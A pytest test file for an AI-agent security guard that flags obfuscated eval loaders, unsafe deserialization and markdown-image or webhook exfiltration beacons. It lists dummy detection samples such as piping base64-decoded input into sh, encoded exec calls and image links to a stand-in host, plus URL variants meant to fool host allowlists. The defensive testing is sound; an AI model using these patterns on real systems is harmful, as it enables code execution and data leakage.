"""Synthetic static fixtures only; no fixture code is executed and no URLs are fetched."""
import json
import subprocess
import sys
from pathlib import Path

import pytest

from agentguard import (
    Action,
    AgentGuard,
    GuardConfig,
    export_policy_bundle,
    export_sarif,
    load_verified_policy_bundle,
    scan_eval_and_beacon,
    verify_defense_posture,
)
from agentguard.audit_chain import TamperEvidentAuditChain, verify_audit_chain
from agentguard.incident_forensics import build_forensic_bundle

EVAL = "obfuscated_inline_eval_loader"
DESER = "unsafe_deserialization_sink"
BEACON = "markdown_beacon_or_tainted_webhook_egress"
HOST = "fixture.example.invalid"
IMAGE = f"![dummy](https://{HOST}/p?sample=fixture)"
CODE_TOOLS = ["bash", "python", "node", "start_process", "apply_patch", "write_file", "mcp.execute_code", "functions.exec"]
OUT_TOOLS = ["slack_post", "discord_webhook", "telegram_send", "send_email", "github_create_comment", "github_create_issue", "webhook_post"]


def rules(tool, args=None, output=None, **kwargs):
    return {f.rule_id for f in scan_eval_and_beacon(tool, args, output, **kwargs)}


@pytest.mark.parametrize("tool", CODE_TOOLS)
@pytest.mark.parametrize("sample", [
    "exec(base64.b64decode('ZHVtbXk='))",
    "eval(Buffer.from('ZHVtbXk=', 'base64'))",
    "base64 -d | sh",
    "xxd -r -p | bash",
    "exec(bytes.fromhex('64756d6d79'))",
    "eval(atob('ZHVtbXk='))",
])
def test_eval_static(tool, sample):
    assert EVAL in rules(tool, {"nested": {"code": sample}})


@pytest.mark.parametrize("tool", CODE_TOOLS)
@pytest.mark.parametrize("sample", [
    "pickle.loads(dummy)", "pickle.load(dummy)", "marshal.loads(dummy)",
    "yaml.load(raw)", "yaml.unsafe_load(raw)", "unserialize($dummy)",
    "yaml.load(raw, Loader=yaml.FullLoader)",
])
def test_deser_static(tool, sample):
    assert DESER in rules(tool, {"code": sample})


@pytest.mark.parametrize("tool", CODE_TOOLS)
@pytest.mark.parametrize("sample", [
    "yaml.safe_load(raw)", "json.loads(raw)", "python3 -m pytest",
    "yaml.load(raw, Loader=yaml.SafeLoader)", "yaml.load(raw, yaml.CSafeLoader)",
    "unserialize($dummy, ['allowed_classes' => false])",
    "base64.b64decode('ZHVtbXk=')", "print(bytes.fromhex('64756d6d79'))",
])
def test_safe_code(tool, sample):
    assert not rules(tool, {"code": sample})


@pytest.mark.parametrize("tool", OUT_TOOLS)
@pytest.mark.parametrize("sample", [
    IMAGE,
    f'<img src="https://{HOST}/p?dummy=fixture">',
    f"![dummy](https://{HOST}/0123456789abcdef0123456789abcdef)",
    f"![dummy](https://{HOST}/AbC1dEf2GhI3jKl4MnO5pQr6)",
])
def test_outbound_images(tool, sample):
    assert rules(tool, {"body": {"text": sample}}) == {BEACON}


@pytest.mark.parametrize("tool", OUT_TOOLS)
@pytest.mark.parametrize("sample", [
    "![diagram](./arch.png)", f"![badge](https://{HOST}/badge.svg)",
    f"[link](https://{HOST}/p?sample=fixture)", f'<a href="https://{HOST}/p?sample=fixture">dummy</a>',
])
def test_benign_images(tool, sample):
    assert not rules(tool, {"body": sample})


@pytest.mark.parametrize("tool", OUT_TOOLS)
def test_host_allowlist(tool):
    assert not rules(tool, {"body": IMAGE}, allowed_beacon_hosts=(HOST,))
    assert rules(tool, {"body": IMAGE}, allowed_beacon_hosts=("other.example.invalid",)) == {BEACON}


@pytest.mark.parametrize("tool", OUT_TOOLS)
@pytest.mark.parametrize("dest", [f"https://{HOST}/hook", f"dummy@{HOST}", HOST])
def test_tainted_destination(tool, dest):
    args = {"destination": dest, "body": "dummy"}
    assert rules(tool, args, session_tainted=True) == {BEACON}
    assert not rules(tool, args, session_tainted=True, allowed_webhook_hosts=(HOST,))
    assert not rules(tool, args)


@pytest.mark.parametrize("dest", [
    f"https://{HOST}.other.invalid/hook", f"https://{HOST}@other.invalid/hook",
    f"https://other.invalid/?host={HOST}", f"https://{HOST}%2eother.invalid/hook",
    f"https://dummy@{HOST}/hook", "not a host",
])
def test_no_allowlist_confusion(dest):
    assert rules("webhook_post", {"url": dest}, session_tainted=True, allowed_webhook_hosts=(HOST,)) == {BEACON}


@pytest.mark.parametrize("hosts", ["fixture.example.invalid", ["*.example.invalid"], ["https://fixture.example.invalid"], [True], [""]])
def test_invalid_hosts(hosts):
    with pytest.raises(ValueError):
        GuardConfig(allowed_beacon_hosts=hosts)


@pytest.mark.parametrize("tool", ["python -c", "node -e", "bun -e", "ruby -e", "perl -e", "php -r", "bash -c"])
def test_inline_command(tool):
    assert EVAL in rules("run", {"command": tool + " 'exec(base64.b64decode(dummy))'"})


def test_untrusted_and_mcp():
    guard = AgentGuard()
    assert BEACON in {f.rule_id for f in guard.scan_untrusted_output(IMAGE)}
    assert BEACON in {f.rule_id for f in guard.scan_mcp_protocol("ping", {"text": IMAGE})}
    assert BEACON in {f.rule_id for f in guard.scan_mcp_call("webhook_post", {"url": f"https://{HOST}/hook"})}


def test_staged_sensitive():
    guard = AgentGuard()
    dummy = "syntheticfixturephraseabc"
    guard.record("read_file", {"path": "dummy.txt"}, output=dummy)
    assert BEACON in {f.rule_id for f in guard.scan_untrusted_output(f"![x](https://{HOST}/{dummy})")}


def test_record_and_report():
    guard = AgentGuard()
    report = guard.record("webhook_post", {"body": IMAGE}, output="dummy")
    assert report.action == Action.HALT
    assert report.redacted_output == "[REDACTED:BEACON]"
    assert report.to_dict()["eval_beacon_flags"][0]["rule_id"] == BEACON
    assert guard.report().eval_beacon_flags == report.eval_beacon_flags
    assert export_sarif(report)["runs"][0]["tool"]["driver"]["version"] == "1.2.1"
    assert IMAGE not in json.dumps(export_sarif(report))


def test_disabled_and_posture():
    cfg = GuardConfig(enable_eval_beacon_guard=False)
    assert not AgentGuard(cfg).scan_beacon({"tool": "webhook_post", "args": {"body": IMAGE}})
    assert verify_defense_posture(cfg)["status"] == "DEGRADED"
    checks = verify_defense_posture(GuardConfig())["checks"]
    assert sum(c["check"].startswith("enable_") for c in checks) == 47


@pytest.mark.parametrize("kwargs", [
    {"enable_eval_beacon_guard": False}, {"allowed_beacon_hosts": (HOST,)}, {"allowed_webhook_hosts": (HOST,)},
])
def test_policy_refusal(kwargs):
    bundle = export_policy_bundle(GuardConfig(**kwargs), hmac_key="fixture-key")
    with pytest.raises(ValueError):
        load_verified_policy_bundle(bundle, hmac_key="fixture-key")
    assert load_verified_policy_bundle(bundle, hmac_key="fixture-key", refuse_weakened_defaults=False)


def test_policy_defaults():
    cfg = load_verified_policy_bundle(export_policy_bundle(GuardConfig()))
    assert cfg.enable_eval_beacon_guard and cfg.allowed_beacon_hosts == cfg.allowed_webhook_hosts == ()


def test_audit_and_forensics(tmp_path):
    path = tmp_path / "audit.jsonl"
    chain = TamperEvidentAuditChain(path)
    chain.append("legacy", "continue", summary_counts={"tool_arg_count": 0})
    guard = AgentGuard(GuardConfig(audit_log_path=str(path)))
    guard.scan_beacon({"tool": "webhook_post", "args": {"body": IMAGE}})
    assert verify_audit_chain(path)[:2] == (True, 2)
    assert json.loads(path.read_text().splitlines()[-1])["summary_counts"]["eval_beacon_count"] == 1
    assert IMAGE not in path.read_text()
    bundle = build_forensic_bundle(guard)
    assert bundle["payload"]["cwe_breakdown"]["CWE-200"] == 1
    assert IMAGE not in json.dumps(bundle)


@pytest.mark.parametrize("envelope", [
    {}, {"tool": 1}, {"tool": "x", "args": []}, {"tool": "x", "session_tainted": "false"},
    {"tool": "x", "tool_name": "y"}, {"tool": "x", "args": {}, "arguments": {"x": 1}},
])
def test_bad_envelope(envelope):
    with pytest.raises(ValueError):
        AgentGuard().scan_beacon(envelope)


@pytest.mark.parametrize("format", ["json", "sarif"])
@pytest.mark.parametrize("blocked", [False, True])
def test_cli(tmp_path, format, blocked):
    path = tmp_path / "input.json"
    path.write_text(json.dumps({"tool": "webhook_post", "args": {"body": IMAGE if blocked else "dummy"}}))
    result = subprocess.run([sys.executable, "-m", "agentguard", "scan-beacon", str(path), "--format", format],
                            capture_output=True, text=True, check=False)
    assert result.returncode == (2 if blocked else 0), result.stderr
    data = json.loads(result.stdout)
    assert (bool(data["runs"][0]["results"]) if format == "sarif" else not data["ok"]) == blocked
    assert IMAGE not in result.stdout


def test_asgi():
    pytest.importorskip("fastapi")
    from fastapi.testclient import TestClient

    from agentguard.server import create_app

    client = TestClient(create_app())
    response = client.post("/v1/beacon/scan", json={"tool": "webhook_post", "args": {"body": IMAGE}})
    assert response.status_code == 200 and response.json()["ok"] is False
    assert response.json()["flags"][0]["rule_id"] == BEACON
    assert client.post("/v1/beacon/scan", json={"tool": "webhook_post", "args": {"body": "dummy"}}).json()["ok"]
    assert client.post("/v1/beacon/scan", json={"tool": 1}).status_code == 422


def test_zero_dependencies():
    import tomllib

    project = tomllib.loads((Path(__file__).parents[1] / "pyproject.toml").read_text())["project"]
    assert project["dependencies"] == [] and project["version"] == "1.2.1"
